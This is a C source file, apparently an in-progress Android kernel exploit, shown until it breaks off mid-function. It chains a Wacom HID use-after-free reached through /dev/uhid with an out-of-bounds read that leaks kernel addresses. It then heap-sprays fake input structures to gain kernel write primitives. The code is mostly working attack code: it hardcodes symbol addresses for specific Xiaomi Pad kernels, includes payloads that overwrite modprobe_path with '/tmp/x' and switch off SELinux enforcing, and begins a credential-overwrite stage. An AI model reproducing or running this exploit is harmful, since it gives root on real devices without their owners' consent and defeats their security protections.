// SPDX-License-Identifier: GPL-2.0
/*
 * M1a: build the self-developed wacom-UAF write chain.
 *
 * Reclaimed touch input_dev (kmalloc-2k) gets grab = H, where H is a fake
 * input_handle living in a uhid anchor's input_buf at a kernel address we
 * leaked with the ToolSerialNumber OOB read.  Hop 1 test: set
 * H->handle_events to an invalid kernel address; the pad MUTE report must
 * branch there and produce a non-fatal Oops (panic_on_oops=0), proving
 * dev->grab -> H->handle_events is reached in input_pass_values().
 *
 * Anchor base leak: three anchors, kmalloc-16k LIFO reuse
 *   A(index 1096) -> LOW1, destroy
 *   B(index 1097) -> HIGH, destroy
 *   HOST(index 1096) -> LOW2; require LOW2 == LOW1, then
 *   HOST base = (HIGH:LOW2) - &HOST->waitq (0x1170).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/un.h>
#include <sys/utsname.h>
#ifdef __ANDROID__
#include <sys/system_properties.h>
#endif

#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define TOUCH_NAME "wacom-pair-touch"
#define PAD_NAME "wacom-pair-pad"
#define ANCHOR_PHYS "uhid-anchor/1096"
#define ANCHOR_NAME "wacom-m1-anchor"

/* link-time symbols from ota_extract/vmlinux.elf (add KASLR slide) */
#define SYM_UIH_WORKER (g_prof.sym_uih_worker)
#define SYM_IHE_DEFAULT (g_prof.sym_ihe_default)
#define SYM_INJECT_EVENT (g_prof.sym_inject_event)
#define SYM_MODPROBE_PATH (g_prof.sym_modprobe_path)
#define SYM_SELINUX_STATE (g_prof.sym_selinux_state)
#define SYM_PANIC_ON_OOPS (g_prof.sym_panic_on_oops)
#define EV_PWR_TYPE 0x16

/* ---- kernel profile: O3 yingtian (verified) / O1 current (skeleton) ---- */
struct o3w_profile {
    const char *name;
    unsigned long long sym_uih_worker, sym_ihe_default, sym_inject_event;
    unsigned long long sym_selinux_state, sym_panic_on_oops;
    unsigned long long sym_file_systems, sym_sysfs_fs_type;
    unsigned long long sym_init_task, sym_init_cred;
    unsigned long long sym_modprobe_path, sym_kptr_restrict;
    unsigned long long sym_cap_keys[5];
    int uhid_data_off, uhid_waitq_self;
    int c_off_h, c_off_p, c_off_d, c_off_e;
    int ih_dev_off, ih_handler_off, ih_events_off, ihandler_event_off;
    int idev_evbit_off, idev_swbit_off, idev_grab_off, idev_event_lock_off;
    int idev_hlist_off, idev_num_vals_off, idev_max_vals_off;
    int idev_vals_off, idev_inhibited_off;
    int is_o1, verified;
};
static struct o3w_profile g_prof;

/* O3 (Xiaomi Pad 9 Pro Max, 6.18.21 g805aa6adea19): verified on device */
static const struct o3w_profile O3_PROFILE = {
    "O3-yingtian-g805aa6adea19",
    0xffffffc080f79ff4ULL, 0xffffffc08021fe3cULL, 0xffffffc0801ee198ULL,
    0xffffffc082959630ULL, 0xffffffc0826cd9e8ULL,
    0xffffffc08294cf98ULL, 0xffffffc082798008ULL,
    0xffffffc0826bf240ULL, 0xffffffc0826d2a50ULL,
    0xffffffc0827588d0ULL, 0xffffffc0826bd9c0ULL,
    { 0xffffffc082950908ULL, 0xffffffc082950920ULL, 0xffffffc082950938ULL,
      0xffffffc082950950ULL, 0xffffffc082950968ULL },
    78, 4464, 0x200, 0x280, 0x322, 0x980,
    0x18, 0x20, 0x28, 0x8,
    0x28, 0xc8, 0x1e8, 0x1f0, 0x5c8, 0x5e8, 0x5ec, 0x5f0, 0x618,
    0, 1,
};

/* O1 current (jinghu/dijun/violin, 6.18.21 g284297031c53): STATIC-VERIFIED.
 * Symbols come from work/audit_o1_405/jinghu/vmlinux.elf.  Struct offsets are
 * the O3 values: P0 calibration (2026-11-25) compared the O1c and O3 vmlinux
 * function code for copy_creds/__set_task_comm/input/uhid functions (542 candidate
 * funcs: 345 identical, 191 pc-relative-only diffs, 6 unrelated subsystem
 * diffs) and dumped the O3 BTF (work/cve99491_self/vmlinux-o3.btf) to confirm
 * every constant (task_struct tasks 1608/pid 1816/cred 2312/real_cred 2304/
 * comm 2328; input_dev evbit 40/swbit 200/grab 488/event_lock 496/h_list
 * 1480/num_vals 1512/max_vals 1516/vals 1520/inhibited 1560; input_handle
 * dev 24/handler 32/handle_events 40; input_handler event 8; uhid_device
 * input_buf 72/waitq 4456).  Still NOT hardware-tested on O1. */
static const struct o3w_profile O1C_PROFILE = {
    "O1-current-g284297031c53-static",
    0xffffffc080f79a34ULL, 0xffffffc08021f634ULL, 0xffffffc0801f0ff4ULL,
    0xffffffc082959630ULL, 0xffffffc0826cd9e8ULL,
    0xffffffc08294cf98ULL, 0xffffffc082798008ULL,
    0xffffffc0826bf240ULL, 0xffffffc0826d2a50ULL,
    0xffffffc0827588d0ULL, 0xffffffc0826bd9c0ULL,
    { 0xffffffc082950908ULL, 0xffffffc082950920ULL, 0xffffffc082950938ULL,
      0xffffffc082950950ULL, 0xffffffc082950968ULL },
    78, 4464, 0x200, 0x280, 0x322, 0x980,
    0x18, 0x20, 0x28, 0x8,
    0x28, 0xc8, 0x1e8, 0x1f0, 0x5c8, 0x5e8, 0x5ec, 0x5f0, 0x618,
    1, 1,
};

/* O3 beta (yingtian/lhasa 6.18.21 gc3cd730ba182): yingtian is promoted to
 * verified=1 via device-identity check in o3w_select_profile(); lhasa and
 * other devices remain verified=0 until separately cleared.
 * The default CVE-2026-98260 chain is fixed on this kernel (POSIX timer
 * teardown moved before exec_task_namespaces), so this profile is only
 * selected for the Wacom chain.  Addresses come from the static beta audit. */
static const struct o3w_profile O3B_PROFILE = {
    "O3-beta-gc3cd730ba182-wacom-static",
    0xffffffc080f77f38ULL, 0xffffffc08021e2b4ULL, 0xffffffc0801efce0ULL,
    0xffffffc082969630ULL, 0xffffffc0826dd9e8ULL,
    0xffffffc08295cf98ULL, 0xffffffc0827a8008ULL,
    0xffffffc0826cf240ULL, 0xffffffc0826e2a50ULL,
    0xffffffc0827688d0ULL, 0xffffffc0826cd9c0ULL,
    { 0xffffffc082960908ULL, 0xffffffc082960920ULL, 0xffffffc082960938ULL,
      0xffffffc082960950ULL, 0xffffffc082960968ULL },
    78, 4464, 0x200, 0x280, 0x322, 0x980,
    0x18, 0x20, 0x28, 0x8,
    0x28, 0xc8, 0x1e8, 0x1f0, 0x5c8, 0x5e8, 0x5ec, 0x5f0, 0x618,
    0, 0,
};

static void mlog(const char *fmt, ...);

static void o3w_get_device(char *buf, size_t sz)
{
    buf[0] = '\0';
#ifdef __ANDROID__
    {
        static const char *const keys[] = {
            "ro.product.device",
            "ro.product.vendor.device",
            "ro.build.product",
        };
        char tmp[PROP_VALUE_MAX + 1];
        size_t i;
        for (i = 0; i < sizeof(keys) / sizeof(keys[0]); i++) {
            int n = __system_property_get(keys[i], tmp);
            if (n > 0) {
                snprintf(buf, sz, "%s", tmp);
                return;
            }
        }
    }
#endif
}

static int o3w_select_profile(int log_file)
{
    struct utsname u;
    const char *want = getenv("O3W_PROFILE");
    char dev[128];
    int is_o3b = 0;
    g_prof = O3_PROFILE; /* default, overwritten below */
    if (uname(&u) != 0) {
        if (log_file)
            mlog("O3W_PROFILE uname failed errno=%d\n", errno);
        else {
            printf("O3W_PROFILE uname failed errno=%d\n", errno);
            fflush(stdout);
        }
        return 3;
    }
    if (want && !strcmp(want, "o3")) {
        g_prof = O3_PROFILE;
    } else if (want && !strcmp(want, "o1c")) {
        g_prof = O1C_PROFILE;
    } else if (want && !strcmp(want, "o3b")) {
        g_prof = O3B_PROFILE;
        is_o3b = 1;
    } else if (strstr(u.release, "g805aa6adea19")) {
        g_prof = O3_PROFILE;
    } else if (strstr(u.release, "g284297031c53")) {
        g_prof = O1C_PROFILE;
    } else if (strstr(u.release, "gc3cd730ba182")) {
        g_prof = O3B_PROFILE;
        is_o3b = 1;
    } else {
        if (log_file)
            mlog("O3W_PROFILE unsupported kernel=%s\n", u.release);
        else {
            printf("O3W_PROFILE unsupported kernel=%s\n", u.release);
            fflush(stdout);
        }
        return 3;
    }
    o3w_get_device(dev, sizeof(dev));
    if (is_o3b && strcmp(dev, "yingtian") == 0) {
        g_prof.name = "O3-beta-gc3cd730ba182-yingtian-wacom";
        g_prof.verified = 1;
    }
    if (log_file)
        mlog("O3W_PROFILE name=%s device=%s is_o1=%d verified=%d\n",
             g_prof.name, dev[0] ? dev : "unknown", g_prof.is_o1, g_prof.verified);
    else {
        printf("O3W_PROFILE name=%s device=%s is_o1=%d verified=%d\n",
               g_prof.name, dev[0] ? dev : "unknown", g_prof.is_o1, g_prof.verified);
        fflush(stdout);
    }
    if (!g_prof.verified && !getenv("O3W_ALLOW_UNVERIFIED")) {
        if (log_file)
            mlog("O3W_PROFILE blocked: unverified profile (set O3W_ALLOW_UNVERIFIED=1 to force)\n");
        else {
            printf("O3W_PROFILE blocked: unverified profile (set O3W_ALLOW_UNVERIFIED=1 to force)\n");
            fflush(stdout);
        }
        return 2;
    }
    return 0;
}

static const char *o3w_env(const char *k, const char *d) { const char *v = getenv(k); return (v && *v) ? v : d; }
static const char *o3w_log_path(void) { return o3w_env("O3W_LOG", "/data/local/tmp/o3w/o3w.log"); }
#define LOG_PATH o3w_log_path()

/* profile offsets come from g_prof (selected by o3w_select_profile) */
#define UHID_DATA_OFF (g_prof.uhid_data_off)
#define UHID_WAITQ_SELF (g_prof.uhid_waitq_self)
#define C_OFF_H (g_prof.c_off_h)
#define C_OFF_P (g_prof.c_off_p)
#define C_OFF_D (g_prof.c_off_d)
#define C_OFF_E (g_prof.c_off_e)
#define IH_DEV_OFF (g_prof.ih_dev_off)
#define IH_HANDLER_OFF (g_prof.ih_handler_off)
#define IH_EVENTS_OFF (g_prof.ih_events_off)
#define IHANDLER_EVENT_OFF (g_prof.ihandler_event_off)
#define IDEV_EVBIT_OFF (g_prof.idev_evbit_off)
#define IDEV_SWBIT_OFF (g_prof.idev_swbit_off)
#define IDEV_GRAB_OFF (g_prof.idev_grab_off)
#define IDEV_EVENT_LOCK_OFF (g_prof.idev_event_lock_off)
#define IDEV_HLIST_OFF (g_prof.idev_hlist_off)
#define IDEV_NUM_VALS_OFF (g_prof.idev_num_vals_off)
#define IDEV_MAX_VALS_OFF (g_prof.idev_max_vals_off)
#define IDEV_VALS_OFF (g_prof.idev_vals_off)
#define IDEV_INHIBITED_OFF (g_prof.idev_inhibited_off)
#define SPRAY_LEN 1664
#define SPRAY_PAIRS 32
#define SPRAY_PER_PAIR 32

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

/* gen_rdesc.py output for index 1096 (waitq low word). */
static const unsigned char rdesc_anchor_lo[] = {
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01, 0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
    0x85, 0x01, 0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a, 0x00, 0x01, 0x2a, 0x47, 0x05,
    0x09, 0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xc0, 0xc0
};

/* gen_rdesc.py output for index 1097 (waitq high word). */
static const unsigned char rdesc_anchor_hi[] = {
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01, 0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
    0x85, 0x01, 0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a, 0x00, 0x01, 0x2a, 0x48, 0x05,
    0x09, 0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xc0, 0xc0
};

/* gen_rdesc.py output for index 2286/2287 (worker.func low/high). */
static const unsigned char rdesc_worker_lo[] = {
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01, 0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
    0x85, 0x01, 0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a, 0x00, 0x01, 0x2a, 0xed, 0x09,
    0x09, 0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xc0, 0xc0
};
static const unsigned char rdesc_worker_hi[] = {
    0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01, 0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
    0x85, 0x01, 0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08,
    0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a, 0x00, 0x01, 0x2a, 0xee, 0x09,
    0x09, 0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75, 0x20, 0x95,
    0x01, 0x81, 0x02, 0xc0, 0xc0
};

static int logfd = -1;

static void mlog(const char *fmt, ...)
{
    char b[256];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if (logfd < 0)
        logfd = open(LOG_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0644);
    if (logfd >= 0) {
        (void)!write(logfd, b, (size_t)n);
        (void)fsync(logfd);
    }
    (void)!write(1, b, (size_t)n);
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int uhid_open(void)
{
    return open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys,
                sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        mlog("UHID_CREATE2 %s: %s\n", name, strerror(errno));
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input_raw(int fd, const unsigned char *data, size_t n)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int g_pump_events;
static int g_pump_last;

static int pump_until_start(int fd, long deadline_ms)
{
    struct uhid_event ev, rep;

    g_pump_events = 0;
    g_pump_last = -1;

    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));

        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        g_pump_events++;
        g_pump_last = ev.type;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

static int find_event_by_phys(const char *phys, char *out, size_t outlen)
{
    long deadline = now_ms() + 3000;

    while (now_ms() < deadline) {
        for (int i = 0; i < 64; i++) {
            char path[32], got[128] = "";
            int fd;

            snprintf(path, sizeof(path), "/dev/input/event%d", i);
            fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
            if (fd < 0)
                continue;
            if (ioctl(fd, EVIOCGPHYS(sizeof(got) - 1), got) >= 0 &&
                strcmp(got, phys) == 0) {
                close(fd);
                snprintf(out, outlen, "%s", path);
                return 0;
            }
            close(fd);
        }
        usleep(150000);
    }
    return -1;
}

static int find_event_by_phys_name(const char *phys, const char *npref,
                                   char *out, size_t outlen)
{
    long deadline = now_ms() + 3000;

    while (now_ms() < deadline) {
        for (int i = 0; i < 64; i++) {
            char path[32], got[128] = "", nm[128] = "";
            int fd;

            snprintf(path, sizeof(path), "/dev/input/event%d", i);
            fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
            if (fd < 0)
                continue;
            if (ioctl(fd, EVIOCGPHYS(sizeof(got) - 1), got) >= 0 &&
                ioctl(fd, EVIOCGNAME(sizeof(nm) - 1), nm) >= 0 &&
                strcmp(got, phys) == 0 &&
                strncmp(nm, npref, strlen(npref)) == 0) {
                close(fd);
                snprintf(out, outlen, "%s", path);
                return 0;
            }
            close(fd);
        }
        usleep(150000);
    }
    return -1;
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms)
{
    long dl = now_ms() + timeout_ms;
    struct input_event ev;

    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));

        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
        }
        usleep(2000);
    }
    return -1;
}

static const unsigned char rdesc_dual[] = {
0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01, 0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00, 0x85, 0x01, 0x05, 0x0d,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x08, 0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a,
    0x00, 0x01, 0x2a, 0x47, 0x05, 0x09, 0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75,
    0x20, 0x95, 0x01, 0x81, 0x02, 0x85, 0x02, 0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
    0x75, 0x08, 0x95, 0x01, 0x81, 0x02, 0x05, 0x0d, 0x1a, 0x00, 0x01, 0x2a, 0x48, 0x05, 0x09,
    0x5b, 0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f, 0x75, 0x20, 0x95, 0x01, 0x81, 0x02, 0xc0,
    0xc0
};

static int anchor_leak_dual(const char *phys, unsigned *low, unsigned *high,
                            int *keep_fd, int *keep_evfd)
{
    int fd = -1, evfd = -1, rc = -1;
    char node[32];
    unsigned char r1[6] = { 0x01, 0x01, 0, 0, 0, 0 };
    unsigned char r2[6] = { 0x02, 0x01, 0, 0, 0, 0 };
    struct input_event ev;

    fd = uhid_open();
    if (fd < 0)
        return -1;
    if (uhid_create(fd, ANCHOR_NAME, phys, 0x2200, rdesc_dual,
                    sizeof(rdesc_dual)) < 0) {
        mlog("dual %s: create failed\n", phys);
        goto out;
    }
    if (!pump_until_start(fd, now_ms() + 8000)) {
        mlog("dual %s: pump failed events=%d last=%d\n", phys, g_pump_events, g_pump_last);
        goto out;
    }
    if (find_event_by_phys(phys, node, sizeof(node)) < 0) {
        mlog("dual %s: node missing\n", phys);
        goto out;
    }
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0) {
        mlog("dual %s: open failed errno=%d\n", phys, errno);
        goto out;
    }
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input_raw(fd, r1, 6) < 0 || read_msc_serial(evfd, low, 800) < 0) {
        mlog("dual %s: low timeout\n", phys);
        goto out;
    }
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    {
        unsigned char rz[2] = { 0x01, 0x00 };  /* InRange=0 clears serial */

        uhid_input_raw(fd, rz, 2);
        usleep(30000);
        while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
            ;
    }
    if (uhid_input_raw(fd, r2, 6) < 0 || read_msc_serial(evfd, high, 800) < 0) {
        mlog("dual %s: high timeout\n", phys);
        goto out;
    }
    *keep_fd = fd;
    *keep_evfd = evfd;
    return 0;
out:
    if (evfd >= 0)
        close(evfd);
    if (fd >= 0) {
        uhid_destroy(fd);
        close(fd);
    }
    return rc;
}

/* Create a wacom anchor with the given crafted descriptor; leak its waitq
 * low/high word via the ToolSerialNumber OOB read.  Returns the leaked word
 * and keeps the anchor open if keep is non-NULL. */
static int anchor_leak(const unsigned char *rdesc, size_t rlen,
                       const char *phys, const char *uniq_phys,
                       unsigned *out, int *keep_fd, int *keep_evfd)
{
    int fd = -1, evfd = -1;
    char node[32];
    unsigned val = 0;
    int rc = -1;

    fd = uhid_open();
    if (fd < 0)
        return -1;
    if (uhid_create(fd, ANCHOR_NAME, phys, 0x2200, rdesc, rlen) < 0) {
        mlog("anchor %s: create failed\n", phys);
        goto out;
    }
    if (!pump_until_start(fd, now_ms() + 2500)) {
        mlog("anchor %s: pump failed\n", phys);
        goto out;
    }
    if (find_event_by_phys(uniq_phys, node, sizeof(node)) < 0) {
        mlog("anchor %s: node not found\n", phys);
        goto out;
    }
    evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (evfd < 0) {
        mlog("anchor %s: open failed errno=%d\n", phys, errno);
        goto out;
    }
    {
        struct input_event ev;
        while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
            ;
    }
    {
        unsigned char rep[6] = { 0x01, 0x01, 0, 0, 0, 0 };

        if (uhid_input_raw(fd, rep, 6) < 0) {
            mlog("anchor %s: input failed\n", phys);
            goto out;
        }
    }
    if (read_msc_serial(evfd, &val, 800) < 0) {
        mlog("anchor %s: serial timeout\n", phys);
        goto out;
    }
    *out = val;
    if (keep_fd) {
        *keep_fd = fd;
        *keep_evfd = evfd;
        return 0;
    }
    rc = 0;
out:
    if (rc != 0) {
        if (evfd >= 0)
            close(evfd);
        if (fd >= 0) {
            uhid_destroy(fd);
            close(fd);
        }
    }
    return rc;
}

static void put64(unsigned char *p, unsigned long long v)
{
    memcpy(p, &v, 8);
}

static void put32(unsigned char *p, unsigned v)
{
    memcpy(p, &v, 4);
}

static unsigned short g_w_code;
static unsigned int g_w_value;
static int g_off = -1;

static void build_anchor_payload(unsigned char *buf, unsigned long long d,
                                 unsigned long long slide, int mode,
                                 unsigned long long target)
{
    unsigned char *h = buf + C_OFF_H;
    unsigned char *p = buf + C_OFF_P;
    unsigned char *dv = buf + C_OFF_D;
    unsigned char *e = buf + C_OFF_E;

    memset(buf, 0, 4096);
    buf[0] = 0x01; /* pen report id 1 */
    buf[1] = 0x01; /* InRange */

    put64(h + IH_DEV_OFF, d + C_OFF_D);
    put64(h + IH_HANDLER_OFF, d + C_OFF_P);
    if (mode == 0) {
        put64(h + IH_EVENTS_OFF, 0x12345000ULL); /* hop 1: invalid target */
    } else {
        put64(h + IH_EVENTS_OFF, SYM_IHE_DEFAULT + slide);
        put64(p + IHANDLER_EVENT_OFF, SYM_INJECT_EVENT + slide);
    }

    if (mode == 6)
        put64(dv + IDEV_EVBIT_OFF, 1ULL << 0 /* EV_SYN */);
    else
        put64(dv + IDEV_EVBIT_OFF, 1ULL << EV_PWR_TYPE);
    put64(dv + IDEV_HLIST_OFF, d + C_OFF_D + IDEV_HLIST_OFF);
    put64(dv + IDEV_HLIST_OFF + 8, d + C_OFF_D + IDEV_HLIST_OFF);
    put64(dv + IDEV_GRAB_OFF, 0);
    put32(dv + IDEV_EVENT_LOCK_OFF, 0);
    put32(dv + IDEV_NUM_VALS_OFF, 0);
    put32(dv + IDEV_MAX_VALS_OFF, 0x1000);
    put64(dv + IDEV_VALS_OFF, target);

    if (mode == 1) {
        /* modprobe_path: record starts at target-2 so the 6 bytes at
         * target become code:value = "/tmp/x". */
        unsigned short code = 0x742f; /* '/' 't' */
        unsigned int value = 0x782f706d; /* 'm' 'p' '/' 'x' */
        unsigned char *r = e;
        memcpy(r, &(unsigned short){EV_PWR_TYPE}, 2);
        memcpy(r + 2, &code, 2);
        memcpy(r + 4, &value, 4);
    } else if (mode == 2) {
        /* selinux_state-1: [type=EV_PWR][code=1][value=0] sets
         * enforcing=0 and initialized=1. */
        unsigned short code = 1;
        unsigned int value = 0;
        unsigned char *r = e;
        memcpy(r, &(unsigned short){EV_PWR_TYPE}, 2);
        memcpy(r + 2, &code, 2);
        memcpy(r + 4, &value, 4);
    } else if (mode == 6) {
        /* zero record: {EV_SYN, SYN_REPORT, 0} -> 8 zero bytes at target */
        unsigned short type = 0;
        unsigned short code = 0;
        unsigned int value = 0;
        unsigned char *r = e;
        memcpy(r, &type, 2); memcpy(r + 2, &code, 2); memcpy(r + 4, &value, 4);
    } else if (mode == 4 || mode == 5) {
        /* generic write: record from g_w_code/g_w_value at target. */
        unsigned short code = g_w_code;
        unsigned int value = g_w_value;
        unsigned char *r = e;
        memcpy(r, &(unsigned short){EV_PWR_TYPE}, 2);
        memcpy(r + 2, &code, 2);
        memcpy(r + 4, &value, 4);
    }
}

static void build_fake_dev(unsigned char *buf, unsigned long long grab,
                           unsigned long long vals)
{
    unsigned long long evbit = 1ULL << 5;  /* EV_SW */
    unsigned long long swbit = 1ULL << 14; /* SW_MUTE_DEVICE */

    memset(buf, 0, SPRAY_LEN);
    memcpy(buf + IDEV_EVBIT_OFF, &evbit, 8);
    memcpy(buf + IDEV_SWBIT_OFF, &swbit, 8);
    memcpy(buf + IDEV_GRAB_OFF, &grab, 8);
    put32(buf + IDEV_NUM_VALS_OFF, 1);
    put32(buf + IDEV_MAX_VALS_OFF, 2);
    memcpy(buf + IDEV_VALS_OFF, &vals, 8);
}

static int spray_fds[SPRAY_PAIRS][2];

static int spray_init(void)
{
    int snd = 1 << 21;

    for (int i = 0; i < SPRAY_PAIRS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fds[i]) < 0)
            return -1;
        setsockopt(spray_fds[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(spray_fds[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
    }
    return 0;
}

static int spray_kmalloc2k(const unsigned char *pat)
{
    int done = 0;

    for (int r = 0; r < SPRAY_PER_PAIR; r++) {
        for (int i = 0; i < SPRAY_PAIRS; i++) {
            if (send(spray_fds[i][0], pat, SPRAY_LEN, MSG_DONTWAIT) ==
                SPRAY_LEN)
                done++;
        }
    }
    mlog("spray sent=%d\n", done);
    return 0;
}


/* ---- M3: arbitrary read via /proc/filesystems, then cred overwrite ---- */
#define SYM_FILE_SYSTEMS (g_prof.sym_file_systems)
#define SYM_SYSFS_FS_TYPE (g_prof.sym_sysfs_fs_type)
#define SYM_KPTR_RESTRICT (g_prof.sym_kptr_restrict)
#define SYM_INIT_TASK (g_prof.sym_init_task)
#define SYM_INIT_CRED (g_prof.sym_init_cred)
#define TS_TASKS_OFF 1608
#define TS_COMM_OFF 2328
#define TS_PID_OFF 1816
#define TS_CRED_OFF 2312
#define TS_REAL_CRED_OFF 2304
static int g_fc_mfd = -1;
#define C_OFF_FS 0xC00

static int g_host_fd = -1;
static int g_pad_fd = -1;
static unsigned long long g_d, g_slide;
static unsigned char g_payload[4096];

static void build_fs_payload(unsigned char *buf, unsigned long long name,
                             unsigned long long next)
{
    build_anchor_payload(buf, g_d, g_slide, 4, 0);
